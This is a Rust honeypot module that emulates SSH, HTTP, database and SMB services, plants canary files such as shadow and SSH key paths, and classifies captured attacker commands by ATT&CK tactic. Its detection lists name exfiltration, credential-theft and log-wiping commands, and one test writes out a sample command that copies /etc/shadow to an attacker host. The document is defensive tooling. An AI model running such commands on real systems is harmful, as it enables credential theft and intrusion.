//! Honeypot service emulation — creates fake services that look real to attackers.
//! Captures every interaction for forensic analysis.

use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::net::SocketAddr;
use uuid::Uuid;

/// Types of honeypot services that can be deployed.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq, Hash)]
pub enum HoneypotService {
    /// Fake SSH server — captures credentials, commands, session recordings.
    Ssh,
    /// Fake HTTP/HTTPS server — captures requests, headers, payloads.
    Http,
    /// Fake FTP server — captures login attempts and file operations.
    Ftp,
    /// Fake SMB/CIFS share — captures lateral movement attempts.
    Smb,
    /// Fake RDP service — captures remote desktop connection attempts.
    Rdp,
    /// Fake database (MySQL/PostgreSQL) — captures SQL injection and queries.
    Database,
    /// Fake Telnet service — captures legacy protocol abuse.
    Telnet,
    /// Fake DNS server — captures DNS tunneling and exfiltration.
    Dns,
    /// Fake SMTP server — captures email-based attacks.
    Smtp,
    /// Fake API endpoint — captures web application attacks.
    RestApi,
    /// Custom protocol honeypot.
    Custom(String),
}

/// Configuration for a honeypot deployment.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HoneypotConfig {
    /// Unique deployment ID.
    pub deployment_id: Uuid,
    /// Service type.
    pub service: HoneypotService,
    /// Listen address.
    pub listen_addr: String,
    /// Listen port.
    pub listen_port: u16,
    /// Banner/version string to present.
    pub banner: String,
    /// Whether to allow authentication (capture creds).
    pub allow_auth: bool,
    /// Maximum session duration (seconds).
    pub max_session_secs: u64,
    /// Fake filesystem to present (for SSH/FTP).
    pub fake_filesystem: Option<FakeFilesystem>,
    /// Alert on first interaction.
    pub alert_immediately: bool,
    /// Interaction level.
    pub interaction_level: InteractionLevel,
}

/// Level of interaction the honeypot provides.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub enum InteractionLevel {
    /// Low — banner grab only, reject connections after capture.
    Low,
    /// Medium — accept connections, capture credentials, limited command response.
    Medium,
    /// High — full fake environment, record all activity.
    High,
}

/// Fake filesystem presented to attackers.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FakeFilesystem {
    /// Root directory entries.
    pub entries: Vec<FakeFileEntry>,
}

/// A fake file or directory in the honeypot.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FakeFileEntry {
    /// Path.
    pub path: String,
    /// Is directory.
    pub is_dir: bool,
    /// File size (fake).
    pub size: u64,
    /// Permissions string.
    pub permissions: String,
    /// Owner.
    pub owner: String,
    /// Contains canary token.
    pub is_canary: bool,
}

/// Captured interaction with a honeypot.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HoneypotInteraction {
    /// Interaction ID.
    pub interaction_id: Uuid,
    /// Deployment that captured this.
    pub deployment_id: Uuid,
    /// Service type.
    pub service: HoneypotService,
    /// Attacker's source address.
    pub source_addr: SocketAddr,
    /// Timestamp.
    pub timestamp: DateTime<Utc>,
    /// Captured credentials (username, password).
    pub credentials: Option<(String, String)>,
    /// Commands executed.
    pub commands: Vec<CapturedCommand>,
    /// HTTP requests captured.
    pub http_requests: Vec<CapturedHttpRequest>,
    /// Raw bytes captured.
    pub raw_bytes: usize,
    /// Session duration.
    pub duration_secs: f64,
    /// Files accessed.
    pub files_accessed: Vec<String>,
    /// Payload data (base64).
    pub payloads: Vec<String>,
}

/// A command captured from an attacker session.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CapturedCommand {
    /// Timestamp.
    pub timestamp: DateTime<Utc>,
    /// Command string.
    pub command: String,
    /// Fake response sent.
    pub response: String,
    /// Was this a known attack command.
    pub is_attack_command: bool,
}

/// A captured HTTP request.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CapturedHttpRequest {
    /// HTTP method.
    pub method: String,
    /// Request path.
    pub path: String,
    /// Headers.
    pub headers: HashMap<String, String>,
    /// Body (if any).
    pub body: Option<String>,
    /// User agent.
    pub user_agent: Option<String>,
    /// Timestamp.
    pub timestamp: DateTime<Utc>,
}

impl HoneypotConfig {
    /// Create an SSH honeypot configuration.
    pub fn ssh(port: u16) -> Self {
        Self {
            deployment_id: Uuid::now_v7(),
            service: HoneypotService::Ssh,
            listen_addr: "0.0.0.0".to_string(),
            listen_port: port,
            banner: "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.4".to_string(),
            allow_auth: true,
            max_session_secs: 300,
            fake_filesystem: Some(FakeFilesystem::default_linux()),
            alert_immediately: true,
            interaction_level: InteractionLevel::High,
        }
    }

    /// Create an HTTP honeypot configuration.
    pub fn http(port: u16) -> Self {
        Self {
            deployment_id: Uuid::now_v7(),
            service: HoneypotService::Http,
            listen_addr: "0.0.0.0".to_string(),
            listen_port: port,
            banner: "Apache/2.4.52 (Ubuntu)".to_string(),
            allow_auth: true,
            max_session_secs: 60,
            fake_filesystem: None,
            alert_immediately: true,
            interaction_level: InteractionLevel::Medium,
        }
    }

    /// Create a database honeypot configuration.
    pub fn database(port: u16) -> Self {
        Self {
            deployment_id: Uuid::now_v7(),
            service: HoneypotService::Database,
            listen_addr: "0.0.0.0".to_string(),
            listen_port: port,
            banner: "5.7.42-0ubuntu0.18.04.1".to_string(),
            allow_auth: true,
            max_session_secs: 120,
            fake_filesystem: None,
            alert_immediately: true,
            interaction_level: InteractionLevel::Medium,
        }
    }

    /// Create an SMB honeypot for lateral movement detection.
    pub fn smb(port: u16) -> Self {
        Self {
            deployment_id: Uuid::now_v7(),
            service: HoneypotService::Smb,
            listen_addr: "0.0.0.0".to_string(),
            listen_port: port,
            banner: "Windows Server 2019".to_string(),
            allow_auth: true,
            max_session_secs: 180,
            fake_filesystem: Some(FakeFilesystem::default_windows_share()),
            alert_immediately: true,
            interaction_level: InteractionLevel::High,
        }
    }
}

impl FakeFilesystem {
    /// Create a default Linux-like filesystem.
    pub fn default_linux() -> Self {
        Self {
            entries: vec![
                FakeFileEntry { path: "/etc/passwd".into(), is_dir: false, size: 2048, permissions: "-rw-r--r--".into(), owner: "root".into(), is_canary: true },
                FakeFileEntry { path: "/etc/shadow".into(), is_dir: false, size: 1024, permissions: "-rw-------".into(), owner: "root".into(), is_canary: true },
                FakeFileEntry { path: "/home/admin/.ssh/id_rsa".into(), is_dir: false, size: 3247, permissions: "-rw-------".into(), owner: "admin".into(), is_canary: true },
                FakeFileEntry { path: "/home/admin/.bash_history".into(), is_dir: false, size: 4096, permissions: "-rw-------".into(), owner: "admin".into(), is_canary: true },
                FakeFileEntry { path: "/var/www/html/config.php".into(), is_dir: false, size: 512, permissions: "-rw-r--r--".into(), owner: "www-data".into(), is_canary: true },
                FakeFileEntry { path: "/opt/backup/database.sql.gz".into(), is_dir: false, size: 52_428_800, permissions: "-rw-r--r--".into(), owner: "root".into(), is_canary: true },
                FakeFileEntry { path: "/root/.aws/credentials".into(), is_dir: false, size: 256, permissions: "-rw-------".into(), owner: "root".into(), is_canary: true },
                FakeFileEntry { path: "/tmp".into(), is_dir: true, size: 0, permissions: "drwxrwxrwt".into(), owner: "root".into(), is_canary: false },
                FakeFileEntry { path: "/var/log".into(), is_dir: true, size: 0, permissions: "drwxr-xr-x".into(), owner: "root".into(), is_canary: false },
            ],
        }
    }

    /// Create a default Windows-like SMB share filesystem.
    pub fn default_windows_share() -> Self {
        Self {
            entries: vec![
                FakeFileEntry { path: r"\\FILESERVER\Shared\Confidential\passwords.xlsx".into(), is_dir: false, size: 15_360, permissions: "RW".into(), owner: "CORP\\admin".into(), is_canary: true },
                FakeFileEntry { path: r"\\FILESERVER\Shared\IT\vpn-config.ovpn".into(), is_dir: false, size: 2048, permissions: "RW".into(), owner: "CORP\\it-admin".into(), is_canary: true },
                FakeFileEntry { path: r"\\FILESERVER\Shared\Finance\budget-2024.xlsx".into(), is_dir: false, size: 524_288, permissions: "R".into(), owner: "CORP\\finance".into(), is_canary: true },
                FakeFileEntry { path: r"\\FILESERVER\Shared\HR\employee-list.csv".into(), is_dir: false, size: 102_400, permissions: "R".into(), owner: "CORP\\hr".into(), is_canary: true },
                FakeFileEntry { path: r"\\FILESERVER\Backup\dc-backup.vhdx".into(), is_dir: false, size: 10_737_418_240, permissions: "R".into(), owner: "CORP\\backup-svc".into(), is_canary: true },
            ],
        }
    }
}

/// Classify captured commands as attack techniques.
pub fn classify_attack_command(cmd: &str) -> Option<(&'static str, &'static str)> {
    let lower = cmd.to_lowercase();
    let patterns: Vec<(&str, &str, &[&str])> = vec![
        ("Reconnaissance", "T1082", &["whoami", "hostname", "uname", "id", "ifconfig", "ipconfig", "systeminfo"]),
        ("Credential Harvesting", "T1003", &["cat /etc/shadow", "cat /etc/passwd", "mimikatz", "hashdump", "secretsdump"]),
        ("Lateral Movement", "T1021", &["ssh ", "psexec", "wmiexec", "smbclient", "net use"]),
        ("Persistence", "T1053", &["crontab", "at ", "schtasks", "systemctl enable"]),
        ("Data Exfiltration", "T1041", &["scp ", "curl ", "wget ", "nc ", "ncat "]),
        ("Privilege Escalation", "T1548", &["sudo ", "su ", "chmod +s", "setuid"]),
        ("Defense Evasion", "T1070", &["rm -rf /var/log", "history -c", "shred ", "wevtutil cl"]),
        ("Discovery", "T1046", &["nmap ", "masscan", "netstat ", "ss -", "arp -"]),
        ("Collection", "T1005", &["tar ", "zip ", "7z ", "find / -name"]),
    ];

    for (tactic, technique, commands) in &patterns {
        if commands.iter().any(|c| lower.contains(c)) {
            return Some((tactic, technique));
        }
    }
    None
}

/// Check if a command is a known attack tool.
pub fn is_known_attack_tool(cmd: &str) -> bool {
    let tools = [
        "nmap", "masscan", "metasploit", "msfconsole", "msfvenom",
        "hydra", "john", "hashcat", "sqlmap", "burp",
        "cobalt", "empire", "powersploit", "bloodhound", "sharphound",
        "mimikatz", "lazagne", "responder", "impacket", "crackmapexec",
        "enum4linux", "nikto", "dirb", "gobuster", "ffuf",
        "chisel", "ligolo", "proxychains", "socat", "plink",
    ];
    let lower = cmd.to_lowercase();
    tools.iter().any(|t| lower.contains(t))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_ssh_honeypot_config() {
        let config = HoneypotConfig::ssh(2222);
        assert_eq!(config.service, HoneypotService::Ssh);
        assert_eq!(config.listen_port, 2222);
        assert!(config.banner.contains("OpenSSH"));
        assert!(config.fake_filesystem.is_some());
    }

    #[test]
    fn test_http_honeypot_config() {
        let config = HoneypotConfig::http(8080);
        assert_eq!(config.service, HoneypotService::Http);
        assert!(config.banner.contains("Apache"));
    }

    #[test]
    fn test_smb_honeypot() {
        let config = HoneypotConfig::smb(445);
        assert_eq!(config.interaction_level, InteractionLevel::High);
        let fs = config.fake_filesystem.unwrap();
        assert!(fs.entries.iter().any(|e| e.is_canary));
    }

    #[test]
    fn test_classify_recon() {
        let result = classify_attack_command("whoami");
        assert!(result.is_some());
        assert_eq!(result.unwrap().0, "Reconnaissance");
    }

    #[test]
    fn test_classify_exfil() {
        let result = classify_attack_command("scp /etc/shadow attacker@evil.com:/loot/");
        assert!(result.is_some());
        assert_eq!(result.unwrap().0, "Data Exfiltration");
    }

    #[test]
    fn test_known_attack_tool() {
        assert!(is_known_attack_tool("nmap -sS 192.168.1.0/24"));
        assert!(!is_known_attack_tool("ls -la"));
    }

    #[test]
    fn test_fake_linux_fs() {
        let fs = FakeFilesystem::default_linux();
        assert!(fs.entries.len() >= 7);
        assert!(fs.entries.iter().filter(|e| e.is_canary).count() >= 5);
    }

    #[test]
    fn test_fake_windows_share() {
        let fs = FakeFilesystem::default_windows_share();
        assert!(fs.entries.len() >= 4);
        assert!(fs.entries.iter().all(|e| e.is_canary));
    }
}
